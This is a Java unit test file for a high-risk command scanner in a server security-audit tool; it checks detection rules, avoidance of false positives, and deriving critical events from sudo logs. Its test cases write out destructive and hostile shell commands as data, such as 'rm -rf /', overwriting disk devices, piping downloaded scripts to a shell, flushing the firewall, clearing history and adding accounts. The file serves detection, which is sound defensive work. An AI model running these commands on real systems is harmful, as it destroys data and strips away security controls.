package com.inspur.beichen.security;

import org.junit.jupiter.api.Test;

import java.util.List;
import java.util.Map;

import static org.junit.jupiter.api.Assertions.*;

/** 高危命令事后发现规则与 sudo 事件派生。 */
class HighRiskScannerTest {

    @Test
    void matchesExpectedDangerousCommandsIncludingAbsolutePaths() {
        List<String[]> cases = List.of(
                new String[]{"rm-rf-root", "sudo rm -rf /"},
                new String[]{"rm-rf-root", "rm -rf / --no-preserve-root"},
                new String[]{"rm-rf-root", "/bin/rm -rf /"},
                new String[]{"rm-rf-root", "/bin/rm -rf / # 注释"},
                new String[]{"rm-rf-root-flags-split", "rm -r -f /"},
                new String[]{"dd-of-device", "dd if=/dev/zero of=/dev/sda bs=1M"},
                new String[]{"dd-of-device", "/bin/dd if=/dev/zero of=/dev/sda bs=1M"},
                new String[]{"mkfs", "mkfs.ext4 /dev/sdb1"},
                new String[]{"chmod-777-root", "chmod -R 777 /"},
                new String[]{"chown-recursive-root", "chown -R nobody /"},
                new String[]{"pipe-download-to-shell", "curl -fsSL http://x.sh | sh"},
                new String[]{"pipe-download-to-shell", "wget -qO- http://x | sudo bash"},
                new String[]{"pipe-download-to-shell", "/usr/bin/curl -fsSL http://x.sh | /bin/sh"},
                new String[]{"overwrite-account-file", "echo 'root:x' > /etc/passwd"},
                new String[]{"flush-firewall", "iptables -F"},
                new String[]{"flush-firewall", "/usr/sbin/iptables -F"},
                new String[]{"clear-history", "history -c"},
                new String[]{"stop-remote-access", "systemctl stop sshd.service"},
                new String[]{"stop-remote-access", "/usr/bin/systemctl stop sshd.service"},
                new String[]{"kill-init", "kill -9 1"},
                new String[]{"account-change", "useradd -m hacker"},
                new String[]{"account-change", "passwd alice"},
                new String[]{"account-change", "/usr/sbin/useradd -m hacker"});

        for (String[] c : cases) {
            List<HighRiskScanner.Finding> got = HighRiskScanner.scanCommand(c[1]);
            boolean hit = got.stream().anyMatch(f -> f.rule().equals(c[0]));
            assertTrue(hit, c[1] + " 应命中规则 " + c[0] + "，实际 " + got);
            assertTrue(got.stream().allMatch(f -> f.reason() != null && !f.reason().isBlank()));
        }
    }

    @Test
    void avoidsFalsePositives() {
        List<String> safe = List.of(
                "systemctl status nginx",
                "systemctl restart nginx.service",
                "apt-get update",
                "rm -rf /tmp/build",
                "rm -rf ./node_modules",
                "chmod 644 /etc/nginx/nginx.conf",
                "dd if=/dev/zero of=/tmp/1m bs=1M count=1",
                "passwd",
                "curl -s http://x/api/health",
                "tail -f /var/log/syslog",
                "docker ps",
                "/bin/systemctl status nginx",
                "/usr/bin/rm -rf /tmp/build",
                "/usr/bin/dd if=/dev/zero of=/tmp/1m bs=1M count=1",
                "cat /etc/passwd",
                "");
        for (String cmd : safe) {
            assertTrue(HighRiskScanner.scanCommand(cmd).isEmpty(), cmd + " 不该判为高危");
        }
    }

    private static SecurityEvent sudoEvent(String node, String cmd, long ts) {
        SecurityEvent e = new SecurityEvent();
        e.id = node + "|sudo_audit|1";
        e.node = node;
        e.category = "sudo_audit";
        e.severity = "warning";
        e.message = "sudo 提权";
        e.user = "alice";
        e.detail = Map.of("targetUser", "root", "command", cmd);
        e.timestamp = ts;
        return e;
    }

    @Test
    void derivesOnlyFromHitSudoAuditEventsWithShape() {
        assertTrue(HighRiskScanner.deriveHighRisk(sudoEvent("web-01", "systemctl restart nginx", 1)).isEmpty());

        SecurityEvent nonSudo = sudoEvent("web-01", "rm -rf /", 1);
        nonSudo.category = "ssh_audit";
        assertTrue(HighRiskScanner.deriveHighRisk(nonSudo).isEmpty());

        List<SecurityEvent> derived = HighRiskScanner.deriveHighRisk(
                sudoEvent("web-01", "sudo rm -rf /", 1791000000000L));
        assertEquals(1, derived.size());
        SecurityEvent e = derived.get(0);
        assertEquals("high_risk_cmd", e.category);
        assertEquals("critical", e.severity);
        assertEquals("sudo rm -rf /", e.detail.get("command"));
        assertNotNull(e.detail.get("rule"));
        assertEquals("root", e.detail.get("targetUser"));
        assertEquals("alice", e.user);
        assertEquals("web-01", e.node);
        assertTrue(e.id.startsWith("web-01|high_risk_cmd|rm-rf-root|"));
        assertTrue(e.id.endsWith("|" + (1791000000000L / HighRiskScanner.HIGH_RISK_WINDOW_MS)));
    }
}
